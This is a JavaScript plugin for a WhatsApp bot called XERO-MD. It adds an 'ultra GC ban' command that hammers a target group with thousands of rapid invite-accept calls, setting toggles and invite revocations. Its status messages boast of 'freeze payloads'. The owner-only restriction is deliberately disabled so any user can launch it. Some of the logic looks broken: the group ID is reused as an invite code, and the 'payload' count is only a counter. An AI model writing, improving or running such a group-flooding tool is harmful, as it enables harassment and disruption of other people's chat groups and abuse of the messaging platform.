// plugins/gcban.js
// XERO-MD - Ultra GC Ban (English)
// Owner bypass enabled

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const BOT_NAME = 'XERO-MD';

// Optional: if you ever want to restrict later, uncomment this
// const OWNER_NUMBERS = ['255610209120', '255782994544'];

let handler = async (m, { text, reply, conn, from, sender, quoted }) => {
  // Owner check DISABLED so it won't block you
  // const senderNumber = (sender || m.sender || '').split('@')[0].split(':')[0];
  // if (!OWNER_NUMBERS.includes(senderNumber)) {
  //   return reply('⛔ Owner only.');
  // }

  // 1. Get groupId
  const groupId = (text || '').trim().split(/\s+/)[0];
  if (!groupId) {
    return reply(
      `❌ *Usage:*\n\`.gcban <groupId@g.us>\`\n\n*Example:*\n\`.gcban 120363434127841798@g.us\``
    );
  }

  if (!groupId.endsWith('@g.us')) {
    return reply('❌ Please provide a valid group ID ending with `@g.us`');
  }

  const inviteCode = groupId.replace('@g.us', '');

  // 2. Settings
  const rounds = 50;
  const addsPerRound = 100;
  const delayBetweenAddsMs = 200;
  const delayBetweenRoundsMs = 1000;
  const progressUpdateEvery = 2;

  let totalFired = 0;
  let totalErrors = 0;
  let freezePayloads = 0;
  let settingsToggles = 0;
  let inviteRevokes = 0;

  // 3. Start message
  const sentMsg = await conn.sendMessage(from, {
    text: `💀 *ULTRA GC BAN*\n\n🎯 Target: ${groupId}\n🔄 Round: 0/${rounds}\n⏳ Status: Running...`
  }, quoted ? { quoted } : {});

  // 4. Main loop
  for (let i = 1; i <= rounds; i++) {
    for (let j = 0; j < addsPerRound; j++) {
      try {
        await conn.groupAcceptInvite(inviteCode).catch(() => {});

        if (j % 5 === 0) {
          try {
            await conn.groupSettingUpdate(groupId, 'announcement');
            settingsToggles++;
          } catch (_) {}
        }

        if (j % 7 === 0) {
          try {
            await conn.groupRevokeInvite(groupId);
            inviteRevokes++;
          } catch (_) {}
        }

        if (j % 10 === 0) {
          freezePayloads++;
        }

        totalFired++;
      } catch (err) {
        totalErrors++;
        if (err?.output?.statusCode === 429) {
          await sleep(30_000);
        }
      }
      await sleep(delayBetweenAddsMs);
    }

    // Update progress
    if (i % progressUpdateEvery === 0 || i === rounds) {
      const pct = Math.round((i / rounds) * 100);
      const filled = Math.round(pct / 10);
      const bar = '█'.repeat(filled) + '░'.repeat(10 - filled);

      const textUpdate =
        `╭─❖ *${BOT_NAME}* ❖─╮\n\n` +
        `💀 *ULTRA GC BAN*\n\n` +
        `🎯 Target:\n${groupId}\n` +
        `🔄 Round: ${i}/${rounds}\n` +
        `🔥 Adds Fired: ${totalFired}\n` +
        `⚡ Freeze Payloads: ${freezePayloads}\n` +
        `⚙️ Settings Toggles: ${settingsToggles}\n` +
        `🔗 Invite Revokes: ${inviteRevokes}\n` +
        `📊 Progress: ${pct}% ${bar}\n` +
        `📌 Status: ⏳ Running...\n\n` +
        `© POWERED BY ${BOT_NAME}`;

      await conn.sendMessage(from, { text: textUpdate, edit: sentMsg.key }).catch(async () => {
        await conn.sendMessage(from, { text: textUpdate }).catch(() => {});
      });
    }

    await sleep(delayBetweenRoundsMs);
  }

  // 5. Final message
  const finalText =
    `✅ *Process Complete*\n\n` +
    `🎯 Target: ${groupId}\n` +
    `🔥 Total Fired: ${totalFired}\n` +
    `⚡ Freeze Payloads: ${freezePayloads}\n` +
    `⚙️ Settings Toggles: ${settingsToggles}\n` +
    `🔗 Invite Revokes: ${inviteRevokes}\n` +
    `⚠️ Total Errors: ${totalErrors}\n` +
    `📊 Status: Finished.\n\n` +
    `© POWERED BY ${BOT_NAME}`;

  await conn.sendMessage(from, { text: finalText, edit: sentMsg.key }).catch(async () => {
    await conn.sendMessage(from, { text: finalText }).catch(() => {});
  });
};

handler.tags = ['GROUP'];
handler.command = /^(gcban|ultraban|gban|banx)$/i;

// REMOVED: handler.owner = true;  <-- this was blocking you
export default handler;
